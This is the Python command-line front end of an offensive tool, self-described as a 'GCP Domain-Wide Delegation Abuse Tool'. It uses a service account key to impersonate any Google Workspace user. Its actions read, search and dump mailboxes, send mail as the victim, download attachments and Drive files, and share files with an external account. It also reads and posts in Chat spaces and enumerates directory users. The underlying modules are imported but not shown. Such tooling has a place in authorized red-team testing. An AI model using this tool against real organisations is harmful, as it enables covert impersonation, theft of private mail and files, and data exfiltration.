#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GCP Domain-Wide Delegation Abuse Tool
Extended CLI with Gmail delegation/signature/vacation/filters/forwarding/search/dump.
Author: Lutzenfried (base), extended for flags by your friendly teammate :)
"""

import argparse
import sys

# Your existing modules (drive/chat) are imported if present
from modules import gmailDumper
try:
    from modules import driveDumper
except Exception:
    driveDumper = None
try:
    from modules import chatInteract
except Exception:
    chatInteract = None

# Optional: small directory helper to enumerate users
try:
    from modules import directoryUtils
except Exception:
    directoryUtils = None

def print_banner():
    version = "3.2.0"
    banner = f"""
██████╗ ███████╗██╗     ███████╗ ██████╗  █████╗ ████████╗███████╗
██╔══██╗██╔════╝██║     ██╔════╝██╔════╝ ██╔══██╗╚══██╔══╝██╔════╝
██║  ██║█████╗  ██║     █████╗  ██║  ███╗███████║   ██║   █████╗
██║  ██║██╔══╝  ██║     ██╔══╝  ██║   ██║██╔══██║   ██║   ██╔══╝
██████╔╝███████╗███████╗███████╗╚██████╔╝██║  ██║   ██║   ███████╗  v{version}
╚═════╝ ╚══════╝╚══════╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝   ╚═╝   ╚══════╝  by @lutzenfried (+extras)
"""
    print(banner)

def main():
    print_banner()

    parser = argparse.ArgumentParser(
        description='GCP Domain-Wide Delegation Abuse Tool (extended)',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )

    # Common
    parser.add_argument('-k', '--key', required=True, help='Service Account Key JSON file path')
    parser.add_argument('-i', '--impersonate', required=True, help='Email address to impersonate')
    parser.add_argument('-m', '--module', required=True,
                        choices=['gmail', 'drive', 'chat', 'directory'],
                        help='Module to use')
    parser.add_argument('-a', '--action', required=True, help='Action to perform')

    # Gmail extras
    parser.add_argument('--label', help='Gmail label name')
    parser.add_argument('--recipient', help='Email recipient')
    parser.add_argument('--subject', help='Email subject')
    parser.add_argument('--content', help='Email/message content')
    parser.add_argument('--query', help='Gmail search query (for gmail.search)')
    parser.add_argument('--message-id', help='Gmail message id (for gmail.dumpMessage)')
    parser.add_argument('--max-results', type=int, default=100, help='Maximum results to return')

    # Drive
    parser.add_argument('--filename', help='Filename for drive operations')
    parser.add_argument('--filepath', help='File path for upload operations')
    parser.add_argument('--foldername', help='Folder name for drive operations')
    parser.add_argument('--external-account', help='External account for drive permissions')

    # Chat
    parser.add_argument('--space-id', help='Space ID for chat operations')
    parser.add_argument('--thread-id', help='Thread ID for chat operations')
    parser.add_argument('--text', help='Message text for chat')
    parser.add_argument('--summary', help='Space summary/name')
    parser.add_argument('--description', help='Space description')
    parser.add_argument('--threaded', action='store_true', help='Create threaded chat space')

    args = parser.parse_args()

    print(f"[*] Authentication: Using Service Account Key")
    print(f"[*] Impersonating: {args.impersonate}")
    print(f"[*] Module: {args.module}")
    print(f"[*] Action: {args.action}\n")

    # ---------------- Gmail ----------------
    if args.module == 'gmail':
        a = args.action

        # Original actions
        if a == 'list':
            gmailDumper.listEmails(args.key, args.impersonate)
        elif a == 'read':
            gmailDumper.readEmails(args.key, args.impersonate)
        elif a == 'listFolders':
            gmailDumper.listFolders(args.key, args.impersonate)
        elif a == 'listFromLabel':
            if not args.label:
                print("[!] --label required for this action"); sys.exit(1)
            gmailDumper.listEmailFromLabel(args.key, args.impersonate, args.label)
        elif a == 'readFromLabel':
            if not args.label:
                print("[!] --label required for this action"); sys.exit(1)
            gmailDumper.readFromLabel(args.key, args.impersonate, args.label)
        elif a == 'send':
            if not all([args.recipient, args.subject, args.content]):
                print("[!] --recipient, --subject, and --content required"); sys.exit(1)
            gmailDumper.sendEmail(args.key, args.impersonate, args.recipient, args.subject, args.content)
        elif a == 'downloadAttachments':
            gmailDumper.downloadAttachments(args.key, args.impersonate)

        # New actions (delegation / signatures / settings / search)
        elif a == 'listDelegates':
            gmailDumper.listDelegates(args.key, args.impersonate)
        elif a == 'listSendAsSignatures':
            gmailDumper.listSendAsSignatures(args.key, args.impersonate)
        elif a == 'getVacation':
            gmailDumper.getVacationResponder(args.key, args.impersonate)
        elif a == 'listFilters':
            gmailDumper.listFilters(args.key, args.impersonate)
        elif a == 'listForwarding':
            gmailDumper.listForwardingAddresses(args.key, args.impersonate)
        elif a == 'search':
            if not args.query:
                print("[!] --query required for gmail.search"); sys.exit(1)
            gmailDumper.searchMessages(args.key, args.impersonate, args.query, args.max_results)
        elif a == 'dumpMessage':
            if not args.message_id:
                print("[!] --message-id required for gmail.dumpMessage"); sys.exit(1)
            gmailDumper.dumpMessageFull(args.key, args.impersonate, args.message_id)
        else:
            print(f"[!] Unknown action for gmail: {a}")

    # ---------------- Drive ----------------
    elif args.module == 'drive':
        if not driveDumper:
            print("[!] driveDumper module not available in modules/"); sys.exit(1)
        a = args.action
        if a == 'listFiles':
            driveDumper.listFiles(args.key, args.impersonate)
        elif a == 'listFolders':
            driveDumper.listFolders(args.key, args.impersonate)
        elif a == 'download':
            if not args.filename:
                print("[!] --filename required"); sys.exit(1)
            driveDumper.downloadFiles(args.key, args.impersonate, args.filename, args.foldername)
        elif a == 'upload':
            if not all([args.filepath, args.filename]):
                print("[!] --filepath and --filename required"); sys.exit(1)
            driveDumper.uploadFiles(args.key, args.impersonate, args.filepath, args.filename, args.foldername)
        elif a == 'modifyPermissions':
            if not all([args.external_account, args.filename]):
                print("[!] --external-account and --filename required"); sys.exit(1)
            driveDumper.modifyPermissions(args.key, args.impersonate, args.external_account, args.filename)
        else:
            print(f"[!] Unknown action for drive: {a}")

    # ---------------- Chat ----------------
    elif args.module == 'chat':
        if not chatInteract:
            print("[!] chatInteract module not available in modules/"); sys.exit(1)
        a = args.action
        if a == 'listSpaces':
            chatInteract.listSpaces(args.key, args.impersonate)
        elif a == 'listMessages':
            if not args.space_id:
                print("[!] --space-id required"); sys.exit(1)
            chatInteract.listSpaceMessages(args.key, args.impersonate, args.space_id, args.max_results)
        elif a == 'readMessages':
            if not args.space_id:
                print("[!] --space-id required"); sys.exit(1)
            chatInteract.readMessages(args.key, args.impersonate, args.space_id, args.max_results)
        elif a == 'sendMessage':
            if not all([args.space_id, args.text]):
                print("[!] --space-id and --text required"); sys.exit(1)
            chatInteract.sendMessage(args.key, args.impersonate, args.space_id, args.text, args.thread_id)
        elif a == 'sendWithAttachment':
            if not all([args.space_id, args.text, args.filepath]):
                print("[!] --space-id, --text, and --filepath required"); sys.exit(1)
            chatInteract.sendMessageWithAttachment(args.key, args.impersonate, args.space_id,
                                                   args.text, args.filepath, args.thread_id)
        elif a == 'downloadAttachments':
            if not args.space_id:
                print("[!] --space-id required"); sys.exit(1)
            chatInteract.downloadAttachments(args.key, args.impersonate, args.space_id, args.max_results)
        elif a == 'getMembers':
            if not args.space_id:
                print("[!] --space-id required"); sys.exit(1)
            chatInteract.getSpaceMembers(args.key, args.impersonate, args.space_id)
        elif a == 'createSpace':
            if not args.summary:
                print("[!] --summary required for space name"); sys.exit(1)
            chatInteract.createSpace(args.key, args.impersonate, args.summary,
                                     args.description or '', args.threaded)
        else:
            print(f"[!] Unknown action for chat: {a}")

    # ---------------- Directory (optional) ----------------
    elif args.module == 'directory':
        if not directoryUtils:
            print("[!] directoryUtils module not available in modules/"); sys.exit(1)
        a = args.action
        if a == 'listUsers':
            directoryUtils.listUsers(args.key, args.impersonate, args.max_results)
        else:
            print(f"[!] Unknown action for directory: {a}")

    print("\n[*] Operation completed.")

if __name__ == '__main__':
    main()